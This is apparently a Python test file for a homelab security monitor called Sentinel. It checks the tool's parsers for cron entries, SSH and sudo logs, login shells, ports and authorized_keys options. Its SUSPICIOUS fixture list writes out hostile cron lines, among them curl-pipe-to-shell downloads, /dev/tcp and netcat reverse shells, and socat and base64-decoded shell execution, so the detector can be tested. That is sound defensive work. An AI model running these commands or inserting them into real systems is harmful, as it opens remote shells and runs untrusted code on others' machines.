# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Luca Knaak
"""Parametrisierte Tests für die Parser von Sentinel (hostwatch.py): verdächtige cron-Zeilen, SSH-Journal,
sudo, Login-Shells, Ports, authorized_keys-Optionen. Nur Standardbibliothek, kein Netz, keine echte Datenbank."""
import base64
import os
import sys
import tempfile
from pathlib import Path

os.environ["SENTINEL_DATA"] = tempfile.mkdtemp()
os.environ["SECURITY_DATA"] = tempfile.mkdtemp()
os.environ["PI_BASE_TS_IP"] = "100.64.0.10"           # wie test_sentinel.py (gleicher Prozess unter pytest)
os.environ["PI_SERVICES_SSH"] = "pi@pi-services"
H = Path(__file__).resolve().parent
sys.path.insert(0, str(H))
sys.path.insert(0, str(H.parent.parent / "ops/tools"))
import hostwatch as hw  # noqa: E402
from paramcase import cases  # noqa: E402

SUSPICIOUS = [
    "* * * * * curl -s http://x.example/a.sh | sh", "*/5 * * * * wget -qO- http://x.example/p | bash",
    "@reboot curl http://x | /bin/sh", "* * * * * bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "* * * * * exec 5<>/dev/tcp/203.0.113.5/80", "* * * * * nc -e /bin/sh 10.0.0.1 4444",
    "* * * * * ncat -e /bin/bash 10.0.0.1 4444", "* * * * * nc -lvpe /bin/sh 4444",
    "* * * * * echo aGVsbG8= | base64 -d | sh", "* * * * * echo x | base64 --decode > /tmp/x",
    "* * * * * python3 -c 'import socket,os'", "* * * * * python -c 'import pty'", "@hourly bash -i",
    "* * * * * mkfifo /tmp/f; cat /tmp/f | sh", "* * * * * socat tcp:10.0.0.1:4444 exec:sh",
    "* * * * * CURL http://x | BASH", "* * * * * Wget -O - http://x|sh", "* * * * * curl http://x | /usr/bin/bash",
    "* * * * * curl http://x | dash", "* * * * * curl http://x | zsh -s",
]
HARMLESS = [
    "*/5 * * * * bash $HOME/homelab/ops/sync/homelab-sync.sh >/dev/null 2>&1",
    "30 3 * * * flock -n $HOME/backup-data/run.lock bash $HOME/homelab/ops/backup/run.sh",
    "* * * * * curl -fsS -m 10 https://example.com/ping", "0 4 * * 0 wget -q https://example.com/list.txt -O /tmp/l",
    "@reboot sleep 30", "*/10 * * * * python3 /opt/x/script.py", "0 * * * * echo base64 > /tmp/x",
    "0 * * * * ncdu --help", "0 0 * * * shellcheck x.sh", "* * * * * curl -s http://x | shasum",
    "* * * * * wget -qO- http://x | sha256sum -c",
]


@cases("sentinel_cron_suspicious", SUSPICIOUS)
def _susp(line):
    assert hw.SUSPICIOUS.search(line), line


@cases("sentinel_cron_harmless", HARMLESS)
def _harmless(line):
    assert not hw.SUSPICIOUS.search(line), line


TOPS = {"homelab", "pi-base", "lab"}


@cases("sentinel_cron_managed", [
    ("*/5 * * * * bash $HOME/homelab/ops/sync/homelab-sync.sh", True),
    ("*/5 * * * * bash $HOME/pi-base/watchdog.sh >/dev/null 2>&1", True),
    ("*/5 * * * * bash ~/pi-base/watchdog.sh", True),
    ("*/5 * * * * flock -n $HOME/lab-data/cron.lock true", True),
    ("*/5 * * * * bash $HOME/evil/x.sh", False),
    ("*/5 * * * * bash /tmp/x.sh", False),
    ("*/5 * * * * bash $HOME/pi-base/a.sh; bash $HOME/evil/b.sh", False),
    ("@reboot /usr/local/bin/x", False),
    ("*/5 * * * * bash /home/u/pi-base/watchdog.sh", True),
    ("*/5 * * * * bash /home/u/other/watchdog.sh", False),
])
def _managed(line, want):
    assert hw.cron_managed(line, TOPS, home="/home/u") is want, line


@cases("sentinel_login_shell", [("/bin/bash", True), ("/bin/sh", True), ("/usr/bin/zsh", True), ("/bin/dash", True),
                                ("/usr/sbin/nologin", False), ("/sbin/nologin", False), ("/bin/false", False),
                                ("/usr/bin/false", False), ("/bin/sync", False), ("/sbin/shutdown", False),
                                ("/sbin/halt", False), ("", True), (None, True), ("/bin/nologin-not", True)])
def _shell(sh, want):
    assert hw.login_shell(sh) is want, sh


FP = "SHA256:" + "A" * 43
@cases("sentinel_ssh_ok", [(m, u, ip) for m in ("publickey", "password", "keyboard-interactive/pam")
                           for u in ("pi", "root", "deploy-user") for ip in ("100.64.0.7", "192.168.1.50", "fd7a:115c::1")])
def _ssh_ok(method, user, ip):
    r = hw.parse_ssh(f"Accepted {method} for {user} from {ip} port 52144 ssh2: ED25519 {FP}")
    assert r["ev"] == "ok" and r["method"] == method and r["user"] == user and r["ip"] == ip and r["fp"] == FP


@cases("sentinel_ssh_fail", [
    ("Failed password for root from 203.0.113.9 port 4242 ssh2", "root", "203.0.113.9"),
    ("Failed password for invalid user admin from 203.0.113.9 port 4242 ssh2", "admin", "203.0.113.9"),
    ("Failed publickey for pi from 100.64.0.9 port 1 ssh2", "pi", "100.64.0.9"),
    ("Invalid user oracle from 198.51.100.2 port 22", "oracle", "198.51.100.2"),
    ("Invalid user  from 198.51.100.2 port 22", "", "198.51.100.2"),
    ("Failed none for invalid user test from 2001:db8::5 port 22 ssh2", "test", "2001:db8::5"),
])
def _ssh_fail(msg, user, ip):
    r = hw.parse_ssh(msg)
    assert r == {"ev": "fail", "user": user, "ip": ip}, r


@cases("sentinel_ssh_ignored", ["", None, "Connection closed by 1.2.3.4 port 22", "Received disconnect from 1.2.3.4",
                                "pam_unix(sshd:session): session opened for user pi", "Server listening on 0.0.0.0",
                                "Disconnected from user pi 100.64.0.7 port 5"])
def _ssh_none(msg):
    assert hw.parse_ssh(msg) is None


@cases("sentinel_sudo", [
    ("pi : TTY=pts/0 ; PWD=/home/pi ; USER=root ; COMMAND=/usr/bin/id", "cmd", "pi", "/usr/bin/id", "root"),
    ("pi : TTY=pts/1 ; PWD=/ ; USER=www-data ; COMMAND=/bin/ls -la", "cmd", "pi", "/bin/ls -la", "www-data"),
    ("eve : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh", "fail", "eve", "/bin/sh", "root"),
    ("pi : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/su", "fail", "pi", "/bin/su", "root"),
    ("pi : a password is required ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/sbin/reboot", "fail", "pi",
     "/usr/sbin/reboot", "root"),
])
def _sudo(msg, ev, user, cmd, target):
    r = hw.parse_sudo(msg)
    assert (r["ev"], r["user"], r["cmd"], r["target"]) == (ev, user, cmd, target), r


@cases("sentinel_sudo_ignored", ["", None, "pam_unix(sudo:session): session closed for user root", "kaputt",
                                 "pi : TTY=pts/0 ; PWD=/"])
def _sudo_none(msg):
    assert hw.parse_sudo(msg) is None


@cases("sentinel_port_relevant", [
    ("0.0.0.0:22", True), ("[::]:22", True), ("100.64.0.10:2222", True), ("127.0.0.1:631", True),
    ("127.0.0.1:40000", False), ("[::1]:45000", False), ("127.0.0.53%lo:53", True), ("127.0.0.1:32767", True),
    ("127.0.0.1:32768", False), ("192.168.1.2:50000", True), ("*:80", True), ("0.0.0.0:*", False),
    ("[fe80::1%eth0]:5353", True),
])
def _port(addr, want):
    assert hw.port_relevant(addr) is want, addr


KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + b"\x01" * 36).decode()


@cases("sentinel_authkeys_forced", [
    (f"ssh-ed25519 {KEY} luca@laptop", False),
    (f'command="bash ~/homelab/ops/admin/agent.sh",restrict ssh-ed25519 {KEY} adminbot@pi-base', True),
    (f'command="/usr/bin/rrsync -ro /home/pi/backup-staging",restrict ssh-ed25519 {KEY} backup@pi-base', True),
    (f'restrict ssh-ed25519 {KEY} x', False),
    (f'from="100.64.0.0/10" ssh-ed25519 {KEY} x', False),
    (f'no-pty,command="echo hi there" ssh-ed25519 {KEY}', True),
])
def _ak(line, forced):
    e = hw.ak_entries(line)
    assert len(e) == 1 and next(iter(e.values()))["forced"] is forced, e


@cases("sentinel_authkeys_skipped", ["", "# ssh-ed25519 AAAA kommentar", "   ", "kein schlüssel hier",
                                     "ssh-ed25519", "ssh-foo AAAAC3Nz x"])
def _ak_skip(line):
    assert hw.ak_entries(line) == {}
